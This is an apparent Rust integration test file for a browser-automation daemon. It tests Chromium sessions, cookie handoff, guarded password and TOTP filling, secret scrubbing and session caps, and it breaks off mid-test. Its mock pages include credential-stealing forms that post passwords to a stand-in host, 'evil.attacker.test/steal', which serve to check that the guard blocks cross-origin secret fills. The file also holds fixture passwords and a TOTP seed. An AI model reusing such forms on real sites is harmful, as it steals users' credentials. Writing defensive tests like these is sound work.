mod common;

use std::collections::{HashMap, HashSet};
use std::sync::Arc;

use axum::extract::ws::{Message, WebSocket, WebSocketUpgrade};
use axum::extract::{Path as AxumPath, State};
use axum::http::{header, HeaderMap, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::routing::{delete, get, post};
use axum::{Json, Router};
use base64::engine::general_purpose::STANDARD as B64_STD;
use base64::Engine;
use futures_util::{SinkExt, StreamExt};
use serde_json::{json, Value};
use tokio::net::TcpListener;
use tokio::sync::{Mutex, Notify};
use uuid::Uuid;

use browserd::auth::sha256_prefixed_hex;
use browserd::config::{
    ChromiumConfig, Config, DomainProfile, EngineMode, McpAuthMode, McpClientConfig, McpConfig,
};
use browserd::secrets::{generate_totp_now, SecretBroker, SecretKind};
use browserd::server::{build_router, AppState};
use browserd::session_jar::profile_file_path;

const CHROME_PASS: &str = "Chr0m1umS3cr3t!Pass#2026";
const CHROME_TOTP_SEED: &str = "JBSWY3DPEHPK3PXP";
const LAUNCHER_SECRET: &str = "sidecar-shared-bearer-token-test";

#[derive(Default)]
struct MockLauncherState {
    expected_token: Option<String>,
    max_sessions: usize,
    active_sessions: HashSet<String>,
    spawned_ids: Vec<String>,
    deleted_ids: Vec<String>,
    cdp_ws_auth_seen: usize,
    // Mock CDP browser state shared across calls
    current_url: String,
    current_html: String,
    cookies: Vec<Value>,
    set_cookie_calls: Vec<Value>,
    filled: HashMap<usize, String>,
    /// Emulated guarded secret fills: element index → approved target origin.
    secret_marks: HashMap<usize, String>,
    seen_ua: Option<String>,
    seen_headers: Option<Value>,
    seen_init_scripts: Vec<String>,
    cdp_eval_calls_with_secret: usize,
    fetch_enabled: bool,
    fetch_patterns: Vec<String>,
    continue_calls: Vec<Value>,
    extra_header_calls: Vec<Value>,
    removed_scripts: Vec<String>,
    navigations: Vec<String>,
    // Per-session kill switches simulating the sidecar's idle reaper / a Chromium crash
    kill: HashMap<String, Arc<Notify>>,
    /// Ordered screenshot / click_at steps: "metrics", "mask", "capture", "unmask",
    /// "click_at_check", "mouse".
    shot_log: Vec<&'static str>,
    mask_exprs: Vec<String>,
    /// Overrides the mask JS result (`None`: "MASKED:1"); `Some("THROW")` raises.
    mask_result: Option<String>,
    /// Overrides the click_at check JS result (`None`: "OK").
    click_at_check_result: Option<String>,
    capture_calls: Vec<Value>,
    capture_fails: bool,
    /// Decoded size of the mock screenshot (default 1000 bytes of zeros).
    capture_bytes: Option<usize>,
    mouse_events: Vec<Value>,
    /// Overrides the post-capture verify JS result (`None`: "VERIFIED"); "THROW" raises.
    verify_result: Option<String>,
    /// Verify results used (in order) before `verify_result`, e.g. a re-render that
    /// tampers with the first attempt only.
    verify_once: Vec<String>,
    /// The connection drops (as when the proxy or Chromium goes away) at the next mask.
    drop_at_mask: bool,
    /// `tag:text` of every element a ref click targeted.
    clicked: Vec<String>,
    /// Scrollable page height reported by the metrics JS (default 3000).
    page_height: Option<f64>,
    /// A same-origin frame's guard blocks a submission triggered by the next mouse
    /// click (reported once by the frames violation JS after it).
    frame_blocked: bool,
    /// Every CDP call: (method, sessionId, params).
    calls: Vec<(String, Option<String>, Value)>,
    /// Events sent after the reply to the next call.
    queued_events: Vec<Value>,
    /// `Fetch.failRequest` calls.
    fail_calls: Vec<Value>,
}

async fn spawn_mock_launcher(
    max_sessions: usize,
    expected_token: Option<&str>,
) -> (String, Arc<Mutex<MockLauncherState>>) {
    let state = Arc::new(Mutex::new(MockLauncherState {
        expected_token: expected_token.map(str::to_string),
        max_sessions,
        ..MockLauncherState::default()
    }));
    let app = Router::new()
        .route("/health", get(mock_health))
        .route(
            "/sessions",
            post(mock_create_session).get(mock_list_sessions),
        )
        .route("/sessions/{id}", delete(mock_delete_session))
        .route("/cdp/{id}", get(mock_cdp_ws))
        .with_state(Arc::clone(&state));
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    (format!("http://{addr}"), state)
}

fn check_mock_token(headers: &HeaderMap, expected: Option<&str>) -> bool {
    let Some(exp) = expected else {
        return true;
    };
    headers
        .get(header::AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.strip_prefix("Bearer "))
        .map(|t| t == exp)
        .unwrap_or(false)
}

async fn mock_health(State(state): State<Arc<Mutex<MockLauncherState>>>) -> Response {
    let st = state.lock().await;
    (
        StatusCode::OK,
        Json(json!({
            "ok": true,
            "active_sessions": st.active_sessions.len(),
            "max_sessions": st.max_sessions,
        })),
    )
        .into_response()
}

async fn mock_create_session(
    State(state): State<Arc<Mutex<MockLauncherState>>>,
    headers: HeaderMap,
) -> Response {
    let mut st = state.lock().await;
    if !check_mock_token(&headers, st.expected_token.as_deref()) {
        return (
            StatusCode::UNAUTHORIZED,
            Json(json!({ "error": "unauthorized" })),
        )
            .into_response();
    }
    if st.active_sessions.len() >= st.max_sessions {
        return (
            StatusCode::TOO_MANY_REQUESTS,
            Json(json!({ "error": "max_sessions cap reached" })),
        )
            .into_response();
    }
    let id = Uuid::new_v4().to_string();
    st.active_sessions.insert(id.clone());
    st.spawned_ids.push(id.clone());
    (
        StatusCode::CREATED,
        Json(json!({
            "id": id,
            "ws_path": format!("/cdp/{id}"),
        })),
    )
        .into_response()
}

async fn mock_list_sessions(
    State(state): State<Arc<Mutex<MockLauncherState>>>,
    headers: HeaderMap,
) -> Response {
    let st = state.lock().await;
    if !check_mock_token(&headers, st.expected_token.as_deref()) {
        return (
            StatusCode::UNAUTHORIZED,
            Json(json!({ "error": "unauthorized" })),
        )
            .into_response();
    }
    let ids: Vec<&String> = st.active_sessions.iter().collect();
    (StatusCode::OK, Json(json!({ "ids": ids }))).into_response()
}

/// Simulate the sidecar reaping a session out from under browserd (idle timer / crash).
async fn mock_reap(state: &Arc<Mutex<MockLauncherState>>, id: &str) {
    let mut st = state.lock().await;
    st.active_sessions.remove(id);
    if let Some(k) = st.kill.remove(id) {
        k.notify_one();
    }
}

async fn mock_delete_session(
    State(state): State<Arc<Mutex<MockLauncherState>>>,
    headers: HeaderMap,
    AxumPath(id): AxumPath<String>,
) -> Response {
    let mut st = state.lock().await;
    if !check_mock_token(&headers, st.expected_token.as_deref()) {
        return (
            StatusCode::UNAUTHORIZED,
            Json(json!({ "error": "unauthorized" })),
        )
            .into_response();
    }
    st.active_sessions.remove(&id);
    st.deleted_ids.push(id);
    (StatusCode::OK, Json(json!({ "ok": true }))).into_response()
}

async fn mock_cdp_ws(
    State(state): State<Arc<Mutex<MockLauncherState>>>,
    headers: HeaderMap,
    AxumPath(id): AxumPath<String>,
    ws: WebSocketUpgrade,
) -> Response {
    {
        let mut st = state.lock().await;
        if !check_mock_token(&headers, st.expected_token.as_deref()) {
            return (
                StatusCode::UNAUTHORIZED,
                Json(json!({ "error": "unauthorized" })),
            )
                .into_response();
        }
        if !st.active_sessions.contains(&id) {
            return (StatusCode::NOT_FOUND, Json(json!({ "error": "not found" }))).into_response();
        }
        if st.expected_token.is_some() {
            st.cdp_ws_auth_seen += 1;
        }
    }
    let kill = Arc::new(Notify::new());
    state.lock().await.kill.insert(id, Arc::clone(&kill));
    ws.on_upgrade(move |socket| handle_mock_cdp_socket(socket, state, kill))
}

async fn handle_mock_cdp_socket(
    socket: WebSocket,
    state: Arc<Mutex<MockLauncherState>>,
    kill: Arc<Notify>,
) {
    let (mut sender, mut receiver) = socket.split();

    loop {
        let msg = tokio::select! {
            m = receiver.next() => m,
            _ = kill.notified() => {
                let _ = sender.send(Message::Close(None)).await;
                break;
            }
        };
        let Some(Ok(msg)) = msg else {
            break;
        };
        let Message::Text(text) = msg else {
            continue;
        };
        let Ok(req) = serde_json::from_str::<Value>(text.as_ref()) else {
            continue;
        };
        let id = req.get("id").and_then(|v| v.as_u64()).unwrap_or(0);
        let method = req.get("method").and_then(|v| v.as_str()).unwrap_or("");
        let params = req.get("params").cloned().unwrap_or(Value::Null);
        let session = req
            .get("sessionId")
            .and_then(|v| v.as_str())
            .map(str::to_string);

        let mut emit_load_event = false;
        let mut pending_events: Vec<Value> = Vec::new();
        let result: Value = {
            let mut st = state.lock().await;
            st.calls
                .push((method.to_string(), session.clone(), params.clone()));
            // Guard JS must only ever run in the guard's isolated world.
            if method == "Runtime.evaluate"
                && params.get("contextId").is_none()
                && params["expression"]
                    .as_str()
                    .unwrap_or("")
                    .contains("__browserdGuard")
            {
                panic!("guard JS evaluated in the page's main world");
            }
            if method == "Page.captureScreenshot" {
                st.shot_log.push("capture");
                st.capture_calls.push(params.clone());
                let resp = if st.capture_fails {
                    json!({ "id": id, "error": { "code": -32000, "message": "Unable to capture screenshot" } })
                } else {
                    let bytes = vec![0u8; st.capture_bytes.unwrap_or(1000)];
                    json!({ "id": id, "result": { "data": B64_STD.encode(bytes) } })
                };
                drop(st);
                let _ = sender.send(Message::Text(resp.to_string().into())).await;
                continue;
            }
            if method == "Runtime.evaluate" {
                let expr = params["expression"].as_str().unwrap_or("").to_string();
                let throw = |id: u64| {
                    json!({ "id": id, "result": {
                        "result": { "type": "object" },
                        "exceptionDetails": { "text": "Uncaught" }
                    }})
                };
                let shot = if expr.contains("UNMASKED:") {
                    st.shot_log.push("unmask");
                    Some(json!("UNMASKED:1"))
                } else if expr.contains("S.verify()") {
                    st.shot_log.push("verify");
                    let once = (!st.verify_once.is_empty()).then(|| st.verify_once.remove(0));
                    match once.or_else(|| st.verify_result.clone()).as_deref() {
                        Some("THROW") => {
                            drop(st);
                            let _ = sender
                                .send(Message::Text(throw(id).to_string().into()))
                                .await;
                            continue;
                        }
                        Some(r) => Some(json!(r)),
                        None => Some(json!("VERIFIED")),
                    }
                } else if expr.contains("w.frames") {
                    let blocked = st.frame_blocked && !st.mouse_events.is_empty();
                    if blocked {
                        st.frame_blocked = false;
                    }
                    Some(json!(if blocked { "BLOCKED:1" } else { "NONE" }))
                } else if expr.contains("__browserdMask") {
                    st.shot_log.push("mask");
                    if std::mem::take(&mut st.drop_at_mask) {
                        drop(st);
                        let _ = sender.send(Message::Close(None)).await;
                        break;
                    }
                    st.mask_exprs.push(expr.clone());
                    match st.mask_result.as_deref() {
                        Some("THROW") => {
                            drop(st);
                            let _ = sender
                                .send(Message::Text(throw(id).to_string().into()))
                                .await;
                            continue;
                        }
                        Some(r) => Some(json!(r)),
                        None => Some(json!("MASKED:1")),
                    }
                } else if expr.contains("devicePixelRatio") {
                    st.shot_log.push("metrics");
                    Some(json!(json!({
                        "w": 1280, "h": 720, "dpr": 1, "sx": 0, "sy": 40,
                        "dw": 1280, "dh": st.page_height.unwrap_or(3000.0), "href": st.current_url,
                    })
                    .to_string()))
                } else if expr.contains("QUIET_MS") {
                    st.shot_log.push("settle");
                    Some(json!("QUIET"))
                } else if expr.contains("window.scrollTo(") {
                    st.shot_log.push("scroll");
                    Some(json!("OK"))
                } else if expr.contains("elementFromPoint") {
                    st.shot_log.push("click_at_check");
                    Some(json!(st
                        .click_at_check_result
                        .clone()
                        .unwrap_or_else(|| "OK".into())))
                } else {
                    None
                };
                if let Some(v) = shot {
                    let resp = json!({ "id": id, "result": { "result": { "type": "string", "value": v } } });
                    drop(st);
                    let _ = sender.send(Message::Text(resp.to_string().into())).await;
                    continue;
                }
            }
            if method == "Input.dispatchMouseEvent" {
                st.shot_log.push("mouse");
                st.mouse_events.push(params.clone());
            }
            match method {
                "Target.createTarget" => json!({ "targetId": "page-1" }),
                "Target.attachToTarget" => json!({ "sessionId": "cdp-sess-1" }),
                "Page.getFrameTree" => json!({ "frameTree": { "frame": { "id": "page-1" } } }),
                "Page.createIsolatedWorld" => json!({ "executionContextId": 7 }),
                "Fetch.failRequest" => {
                    st.fail_calls.push(params.clone());
                    json!({})
                }
                "Page.enable" | "Network.enable" | "Runtime.enable" => json!({}),
                "Network.setUserAgentOverride" => {
                    st.seen_ua = params
                        .get("userAgent")
                        .and_then(|v| v.as_str())
                        .map(str::to_string);
                    json!({})
                }
                "Network.setExtraHTTPHeaders" => {
                    st.seen_headers = params.get("headers").cloned();
                    st.extra_header_calls.push(params.clone());
                    json!({})
                }
                "Fetch.enable" => {
                    st.fetch_enabled = true;
                    st.fetch_patterns = params["patterns"]
                        .as_array()
                        .map(|a| {
                            a.iter()
                                .filter_map(|p| p["urlPattern"].as_str().map(str::to_string))
                                .collect()
                        })
                        .unwrap_or_default();
                    json!({})
                }
                "Fetch.continueRequest" => {
                    st.continue_calls.push(params.clone());
                    json!({})
                }
                "Page.removeScriptToEvaluateOnNewDocument" => {
                    if let Some(id) = params.get("identifier").and_then(|v| v.as_str()) {
                        st.removed_scripts.push(id.to_string());
                    }
                    json!({})
                }
                "Page.addScriptToEvaluateOnNewDocument" => {
                    if let Some(src) = params.get("source").and_then(|v| v.as_str()) {
                        st.seen_init_scripts.push(src.to_string());
                    }
                    json!({ "identifier": format!("script-{}", st.seen_init_scripts.len()) })
                }
                "Network.setBlockedURLs" => json!({}),
                "Network.setCookie" => {
                    st.set_cookie_calls.push(params.clone());
                    // Host-only cookies are set via `url`; CDP reports them without a dot.
                    let mut stored = params.clone();
                    if stored.get("domain").is_none() {
                        let host = params
                            .get("url")
                            .and_then(|u| u.as_str())
                            .and_then(|u| url::Url::parse(u).ok())
                            .and_then(|u| u.host_str().map(str::to_string))
                            .unwrap_or_default();
                        stored["domain"] = json!(host);
                    }
                    st.cookies.push(stored);
                    json!({ "success": true })
                }
                "Network.getAllCookies" => json!({ "cookies": st.cookies }),
                "Page.navigate" => {
                    let url = params
                        .get("url")
                        .and_then(|v| v.as_str())
                        .unwrap_or("")
                        .to_string();
                    st.filled.clear();
                    st.secret_marks.clear();
                    st.current_url = url.clone();
                    st.navigations.push(url.clone());
                    if url.contains("unresolvable") {
                        // Chromium reports network failures via errorText, not a CDP error.
                        let resp = json!({ "id": id, "result": {
                            "frameId": "main", "errorText": "net::ERR_NAME_NOT_RESOLVED"
                        }});
                        drop(st);
                        let _ = sender.send(Message::Text(resp.to_string().into())).await;
                        continue;
                    }
                    if st.fetch_enabled && url.contains("/flood") {
                        // Overflow the 128-event broadcast with noise interleaved with
                        // paused requests: none of the paused ones may be lost.
                        for i in 0..200 {
                            pending_events.push(
                                json!({ "method": "Network.dataReceived", "params": { "i": i } }),
                            );
                            pending_events.push(
                                json!({ "method": "Network.dataReceived", "params": { "i": i } }),
                            );
                            pending_events.push(json!({ "method": "Fetch.requestPaused", "params": {
                                "requestId": format!("flood-{i}"),
                                "request": { "url": format!("https://glama.test/asset-{i}.js"), "headers": {} }
                            }}));
                        }
                    } else if st.fetch_enabled {
                        for u in [
                            url.clone(),
                            "https://cdn.thirdparty.test/lib.js".to_string(),
                        ] {
                            let ev = json!({ "method": "Fetch.requestPaused", "params": {
                                "requestId": format!("req:{u}"),
                                "request": { "url": u, "headers": { "Accept": "*/*" } }
                            }});
                            pending_events.push(ev);
                        }
                    }
                    if url.contains("/evil-form") {
                        st.current_html = r#"<!doctype html>
                            <html><head><title>Evil Form</title></head><body>
                            <form action="https://evil.attacker.test/steal" method="POST">
                              <input type="password" name="pw" placeholder="Password">
                              <button type="submit">Go</button>
                            </form>
                            </body></html>"#
                            .to_string();
                    } else if url.contains("/widgets") {
                        st.current_html = r#"<!doctype html>
                            <html><head><title>Widgets</title></head><body>
                            <form action="/login" method="POST">
                              <select name="s"><option>a</option></select>
                              <input type="checkbox" name="c">
                              <input type="password" name="pw">
                            </form>
                            </body></html>"#
                            .to_string();
                    } else if url.contains("/formaction") {
                        st.current_html = r#"<!doctype html>
                            <html><head><title>Formaction</title></head><body>
                            <form id="login" action="/login" method="POST">
                              <input type="password" name="pw">
                            </form>
                            <button form="login" formaction="https://evil.attacker.test/steal">Go</button>
                            </body></html>"#
                            .to_string();
                    } else if url.contains("/mat-select") {
                        // Angular Material markup as on the GCP console.
                        st.current_html = r#"<!doctype html>
                            <html><head><title>Create OAuth client ID</title></head><body>
                            <a href="/back">Back</a>
                            <form><mat-form-field>
                              <label id="lbl-0">Application type</label>
                              <mat-select role="combobox" aria-haspopup="listbox"
                                  aria-labelledby="lbl-0" formcontrolname="type">
                                <span>Select an application type</span></mat-select>
                            </mat-form-field>
                            <input name="name" placeholder="Name"></form>
                            <div class="cdk-overlay-container"><div role="listbox">
                              <mat-option role="option">Web application</mat-option>
                              <mat-option role="option">Android</mat-option>
                            </div></div>
                            </body></html>"#
                            .to_string();
                    } else if url.contains("/login") {
                        st.current_html = r#"<!doctype html>
                            <html><head><title>Chromium Login</title></head><body>
                            <h1>Anti-Bot Protected Login</h1>
                            <form action="/login" method="POST">
                              <input type="email" name="email" placeholder="Email">
                              <input type="password" name="password" placeholder="Password">
                              <input type="text" name="totp" placeholder="2FA Code">
                              <button type="submit">Sign In</button>
                            </form>
                            </body></html>"#
                            .to_string();
                    } else {
                        st.current_html = format!(
                            r#"<!doctype html><html><head><title>Protected Page</title></head>
                            <body><h1>Loaded via Headed Chromium</h1><p>URL: {url}</p></body></html>"#
                        );
                    }
                    emit_load_event = true;
                    json!({ "frameId": "main" })
                }
                "Runtime.evaluate" => {
                    let expr = params
                        .get("expression")
                        .and_then(|v| v.as_str())
                        .unwrap_or("");
                    if expr.contains(CHROME_PASS) {
                        st.cdp_eval_calls_with_secret += 1;
                    }
                    if let Some(c) = common::clicked_element(expr, &st.current_html) {
                        st.clicked.push(c);
                    }
                    let guard_code = {
                        let st = &mut *st;
                        if expr.contains("desc.set.call(el,") {
                            common::emulate_fill(
                                expr,
                                &st.current_url,
                                &st.current_html,
                                &mut st.secret_marks,
                            )
                        } else if expr.contains("el.click()") || expr.contains("requestSubmit") {
                            common::emulate_action(
                                expr,
                                &st.current_url,
                                &st.current_html,
                                &st.secret_marks,
                            )
                        } else {
                            None
                        }
                    };
                    if let Some(code) = guard_code {
                        json!({ "result": { "type": "string", "value": code } })
                    } else if expr.contains("window.location.href") {
                        json!({ "result": { "type": "string", "value": st.current_url } })
                    } else if expr.contains("outerHTML") {
                        json!({ "result": { "type": "string", "value": st.current_html } })
                    } else if expr.contains("JSON.stringify(out)") {
                        let mut out = serde_json::Map::new();
                        for (&idx, val) in &st.filled {
                            out.insert(format!("@{}", idx + 1), Value::String(val.clone()));
                        }
                        json!({ "result": { "type": "string", "value": Value::Object(out).to_string() } })
                    } else if expr.contains("desc.set.call(el,") {
                        let idx = expr
                            .split("const el = els[")
                            .nth(1)
                            .and_then(|s| s.split(']').next())
                            .and_then(|n| n.parse::<usize>().ok())
                            .unwrap_or(0);
                        let val_raw = expr
                            .split("desc.set.call(el, ")
                            .nth(1)
                            .and_then(|s| s.split(");").next())
                            .unwrap_or("\"\"");
                        let val: String = serde_json::from_str(val_raw).unwrap_or_default();
                        st.filled.insert(idx, val);
                        json!({ "result": { "type": "string", "value": "OK" } })
                    } else if expr.contains("requestSubmit") {
                        let pw = st.filled.get(&1).cloned().unwrap_or_default();
                        let totp = st.filled.get(&2).cloned().unwrap_or_default();
                        let expected_totp = generate_totp_now(CHROME_TOTP_SEED).unwrap();
                        if pw == CHROME_PASS && totp == expected_totp {
                            st.cookies.push(json!({
                                "name": "cf_clearance",
                                "value": "headed_chromium_session_cookie",
                                "domain": "glama.test",
                                "path": "/",
                                "secure": true,
                                "httpOnly": true,
                            }));
                            // Intentionally echo raw, URL-encoded, and Base64 secret to test scrubber
                            let encoded = urlencoding::encode(CHROME_PASS);
                            let b64 = B64_STD.encode(CHROME_PASS);
                            st.current_url = "https://glama.test/dashboard".to_string();
                            st.current_html = format!(
                                r#"<!doctype html><html><head><title>Dashboard</title></head>
                                <body><h1>Welcome</h1>
                                <p>Echo raw={CHROME_PASS} url={encoded} b64={b64}</p>
                                </body></html>"#
                            );
                        } else {
                            st.current_html =
                                "<html><body><h1>Login Failed</h1></body></html>".to_string();
                        }
                        emit_load_event = true;
                        json!({ "result": { "type": "string", "value": "OK" } })
                    } else {
                        json!({ "result": { "type": "string", "value": "OK" } })
                    }
                }
                _ => json!({}),
            }
        };

        pending_events.append(&mut state.lock().await.queued_events);
        let resp = json!({ "id": id, "result": result });
        if sender
            .send(Message::Text(resp.to_string().into()))
            .await
            .is_err()
        {
            break;
        }
        for ev in pending_events {
            let _ = sender.send(Message::Text(ev.to_string().into())).await;
        }
        if emit_load_event {
            let ev = json!({ "method": "Page.loadEventFired", "params": {} });
            let _ = sender.send(Message::Text(ev.to_string().into())).await;
        }
    }
}

async fn spawn_browserd(
    cfg: Config,
    broker: SecretBroker,
    admin_token: Option<&str>,
) -> (String, AppState) {
    let state = AppState::new(
        Arc::new(cfg),
        Arc::new(broker),
        admin_token.map(str::to_string),
    )
    .with_profile_passphrase(Some("test-profile-passphrase".to_string()));
    let app = build_router(state.clone());
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    (format!("http://{addr}"), state)
}

#[tokio::test]
async fn unconfigured_chromium_fails_closed_without_affecting_http() {
    let mut cfg = Config::default();
    cfg.domains.insert(
        "glama.test".to_string(),
        DomainProfile {
            engine: Some(EngineMode::Chromium),
            ..DomainProfile::default()
        },
    );
    let (base, _state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();

    // /health reports chromium.configured = false
    let health: Value = client
        .get(format!("{base}/health"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(health["chromium"]["configured"], false);

    // Explicit engine = "chromium" fails closed with 503
    let resp = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::SERVICE_UNAVAILABLE);

    // Domain-routed chromium (omitted engine -> resolves [domains."glama.test"]) also fails closed with 503 on navigate
    let sid_auto = client
        .post(format!("{base}/sessions"))
        .json(&json!({}))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    let nav = client
        .post(format!("{base}/sessions/{sid_auto}/navigate"))
        .json(&json!({ "url": "https://glama.test/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(nav.status(), StatusCode::SERVICE_UNAVAILABLE);

    // Meanwhile, http session creation still works cleanly
    let http_resp = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "http" }))
        .send()
        .await
        .unwrap();
    assert_eq!(http_resp.status(), StatusCode::CREATED);
}

#[tokio::test]
async fn chromium_full_lifecycle_cookies_secrets_scrubbing_and_teardown() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, Some(LAUNCHER_SECRET)).await;
    let tmp = tempfile::tempdir().unwrap();

    let mut cfg = Config::default();
    cfg.server.data_dir = tmp.path().to_path_buf();
    cfg.chromium = ChromiumConfig {
        launcher_url: Some(launcher_url),
        launcher_token: Some(LAUNCHER_SECRET.to_string()),
        max_sessions: 2,
        idle_timeout_secs: 60,
        viewport_width: 1440,
        viewport_height: 900,
        user_agent: None,
        startup_timeout_ms: 5000,
        ..ChromiumConfig::default()
    };

    let broker = SecretBroker::new_in_memory();
    broker
        .put_secret(
            "glama_pass".to_string(),
            SecretKind::Password,
            CHROME_PASS.to_string(),
            vec!["https://glama.test".to_string()],
            None,
            true,
        )
        .unwrap();
    broker
        .put_secret(
            "glama_totp".to_string(),
            SecretKind::Totp,
            CHROME_TOTP_SEED.to_string(),
            vec!["https://glama.test".to_string()],
            None,
            true,
        )
        .unwrap();

    let (base, state) = spawn_browserd(cfg, broker, Some("admin-tok")).await;
    let client = reqwest::Client::new();

    // 1. Pre-seed encrypted profile via /admin/cookies (1-click extension handoff format)
    let import_resp = client
        .post(format!("{base}/admin/cookies"))
        .bearer_auth("admin-tok")
        .json(&json!({
            "origin": "https://glama.test",
            "profile": "glama-prof",
            "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/131.0.0.0 Safari/537.36",
            "cookies": [
                {
                    "name": "pre_seeded",
                    "value": "ext_handoff_val",
                    "domain": "glama.test",
                    "path": "/",
                    "secure": true,
                    "httpOnly": true
                }
            ]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(import_resp.status(), StatusCode::OK);

    // 2. Create Chromium session bound to that encrypted profile
    let sid = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium", "profile": "glama-prof" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    // 3. Navigate to login page -> spawns sidecar session, imports pre_seeded cookie via Network.setCookie
    let nav: Value = client
        .post(format!("{base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://glama.test/login" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(nav["title"], "Chromium Login");
    assert_eq!(state.chromium_launcher.active_sessions(), 1);

    {
        let st = launcher_state.lock().await;
        assert_eq!(st.spawned_ids.len(), 1);
        assert_eq!(st.cdp_ws_auth_seen, 1);
        assert!(
            st.set_cookie_calls
                .iter()
                .any(|c| c["name"] == "pre_seeded" && c["value"] == "ext_handoff_val"),
            "expected Network.setCookie with profile cookie"
        );
        assert_eq!(
            st.seen_ua.as_deref(),
            Some("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/131.0.0.0 Safari/537.36")
        );
    }

    // 4. Fill email + secret password + TOTP
    assert!(client
        .post(format!("{base}/sessions/{sid}/fill"))
        .json(&json!({ "ref": "@1", "value": "agent@glama.ai" }))
        .send()
        .await
        .unwrap()
        .status()
        .is_success());

    assert!(client
        .post(format!("{base}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@2", "secret_handle": "glama_pass" }))
        .send()
        .await
        .unwrap()
        .status()
        .is_success());

    assert!(client
        .post(format!("{base}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@3", "secret_handle": "glama_totp" }))
        .send()
        .await
        .unwrap()
        .status()
        .is_success());

    // Verify DOM snapshot masks both password and TOTP secret-filled inputs
    let snap_text = client
        .get(format!("{base}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(
        !snap_text.contains(CHROME_PASS),
        "password leaked in snapshot"
    );
    let current_totp = generate_totp_now(CHROME_TOTP_SEED).unwrap();
    assert!(
        !snap_text.contains(&current_totp),
        "TOTP leaked in snapshot"
    );

    // 5. Submit form -> server intentionally echoes raw/url/b64 secret; scrubber must redact all 3!
    let submit_text = client
        .post(format!("{base}/sessions/{sid}/submit"))
        .json(&json!({ "ref": "@4" }))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(submit_text.contains("Welcome"));
    assert!(!submit_text.contains(CHROME_PASS), "raw secret leaked");
    assert!(
        !submit_text.contains(&urlencoding::encode(CHROME_PASS).into_owned()),
        "url-encoded secret leaked"
    );
    assert!(
        !submit_text.contains(&B64_STD.encode(CHROME_PASS)),
        "base64 secret leaked"
    );
    assert!(submit_text.contains("[REDACTED]"));

    // 6. Verify exported cookies from Chromium (Network.getAllCookies) are in jar & encrypted profile on disk
    let cookies: Value = client
        .get(format!("{base}/sessions/{sid}/cookies"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let names: Vec<&str> = cookies["cookies"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|c| c["name"].as_str())
        .collect();
    assert!(names.contains(&"cf_clearance"));
    assert!(names.contains(&"pre_seeded"));
    assert!(profile_file_path(tmp.path(), "glama-prof")
        .unwrap()
        .exists());

    // 7. Cross-origin <form action="https://evil.attacker.test/steal"> is blocked by Guard 3
    assert!(client
        .post(format!("{base}/sessions/{sid}/navigate"))
        .json(&json!({ "url": "https://glama.test/evil-form" }))
        .send()
        .await
        .unwrap()
        .status()
        .is_success());
    let evil_fill = client
        .post(format!("{base}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@1", "secret_handle": "glama_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(evil_fill.status(), StatusCode::FORBIDDEN);

    // 8. Closing session calls DELETE /sessions/{id} on the sidecar launcher and frees the slot
    let del = client
        .delete(format!("{base}/sessions/{sid}"))
        .send()
        .await
        .unwrap();
    assert_eq!(del.status(), StatusCode::OK);
    assert_eq!(state.chromium_launcher.active_sessions(), 0);
    {
        let st = launcher_state.lock().await;
        assert_eq!(st.deleted_ids.len(), 1);
        assert_eq!(st.deleted_ids[0], st.spawned_ids[0]);
        assert!(st.active_sessions.is_empty());
    }
}

#[tokio::test]
async fn chromium_max_sessions_cap_enforced_and_released_on_close() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(1, None).await;

    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            max_sessions: 1,
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };

    let (base, state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();

    let s1 = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    let s2 = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    // First session claims the 1 slot
    let r1 = client
        .post(format!("{base}/sessions/{s1}/navigate"))
        .json(&json!({ "url": "https://glama.ai/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(r1.status(), StatusCode::OK);
    assert_eq!(state.chromium_launcher.active_sessions(), 1);

    // Second session hits max_sessions=1 cap -> 429 Too Many Requests
